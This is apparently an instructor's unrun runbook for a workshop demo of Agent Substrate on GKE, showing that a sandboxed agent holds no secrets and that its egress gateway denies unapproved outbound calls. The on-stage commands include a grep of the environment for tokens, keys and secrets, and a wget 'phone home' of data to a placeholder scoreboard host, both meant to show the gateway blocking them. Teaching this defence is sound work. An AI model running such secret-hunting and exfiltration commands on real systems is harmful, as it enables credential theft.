# Closing demo: "Nothing in the hands worth stealing" (Agent Substrate)

A 3-minute instructor-only demo at the end of Lab 4. Attendees watch; they don't install this.
Built from Agent Substrate's own `sandbox` demo, its egress gateway on the **agentgateway** dataplane,
and egress credential injection.

**Status: written from the Substrate docs, not yet run. Do the full build on Wednesday.**

## The point it makes

| Lab 3 and 4 | Substrate |
|---|---|
| The secret is hidden from the sandbox | The secret is **never** in the sandbox. The gateway adds it on the way out. |
| NetworkPolicy blocks the internet | Default-deny egress per agent, with its own identity (SPIFFE) |
| agentgateway in front of MCP tools | agentgateway in front of **all** outbound traffic |

## Build it (Wednesday, on your own laptop, not Cloud Shell)

Requirements from the GKE install guide: GKE **Standard** (Autopilot isn't supported), version 1.37+,
Dataplane V2, `c3-standard-4` or larger nodes, and the installer run from a local machine
(Cloud Shell's 5 GB disk is too small). Use your own billing, not an attendee credit.

1. Create the cluster and install Substrate by following the GKE guide:
   https://docs.cloud.google.com/kubernetes-engine/ai-ml/install-overview-substrate
   When you run `deploy ate-system`, add:
   ```bash
   --atenet-dataplane=agentgateway \
   --credential-provider='{"name":"k8s.io"}'
   ```
2. Deploy Substrate's interactive sandbox demo and its client (from a clone of `agent-substrate/substrate`):
   ```bash
   go run ./cmd/ate-setup deploy demo sandbox
   go install ./cmd/kubectl-ate
   go build -o bin/sandbox-client ./demos/sandbox/client
   kubectl ate create actor agent-1 -a ate-demo-sandbox --template sandbox-template
   ```
3. Deploy the payments API and its secret, and let only this atespace read it:
   ```bash
   kubectl apply -f vault-api.yaml
   kubectl -n ate-system patch configmap k8s-credential-provider-namespace-policy \
     --type merge --patch-file namespace-policy-patch.yaml
   kubectl -n ate-system rollout restart deployment/k8s-credential-provider
   ```
4. Give the agent its one allowed destination:
   ```bash
   kubectl ate create egress-policy agent-1 -a ate-demo-sandbox -f egress-policy.yaml
   ```
5. Rehearse the three commands below until they work every time.

## On stage (3 minutes)

Terminal 1 (start before the session): `kubectl ate proxy actor agent-1 -a ate-demo-sandbox`

Terminal 2:
```bash
./bin/sandbox-client --atenet=localhost:8000 --atespace=ate-demo-sandbox --name=agent-1
```

Then, inside the sandbox:

```sh
# 1. "Where's the key?"  There isn't one.
env | grep -i -E 'token|key|flag|secret' || echo "nothing here"

# 2. "Use the key you don't have."  Placeholder in, authorized out.
wget -qO- --header='Authorization: placeholder' http://vault-api.payments.svc.cluster.local/

# 3. Flag 3 again: phone home to the scoreboard.  Denied at the gateway.
wget -qO- -T 5 "https://YOUR-SCOREBOARD.a.run.app/collect?h=chamod&k=anything" || echo "blocked"
```

Optional, if time allows: show the gateway's log line for the denied request:
`kubectl -n ate-system logs deployment/atenet-egress --tail 20`

## Things to check in the dry run

- [ ] The sandbox image has `wget` with `--header` (BusyBox does). If not, `apk add curl` in the template.
- [ ] The `credentialUri` path resolves (`ate-secret://k8s.io/default/payments/payments-api/token`). A 403 means the namespace policy didn't load; restart the provider again.
- [ ] DNS for `vault-api.payments.svc.cluster.local` works from inside the actor. If not, use the Service IP and add it under the rule's address match.
- [ ] Step 3 fails fast. If it hangs, keep the `-T 5`.
- [ ] Delete everything after the event, **including the 500 GiB PostgreSQL disk**, which outlives the cluster.
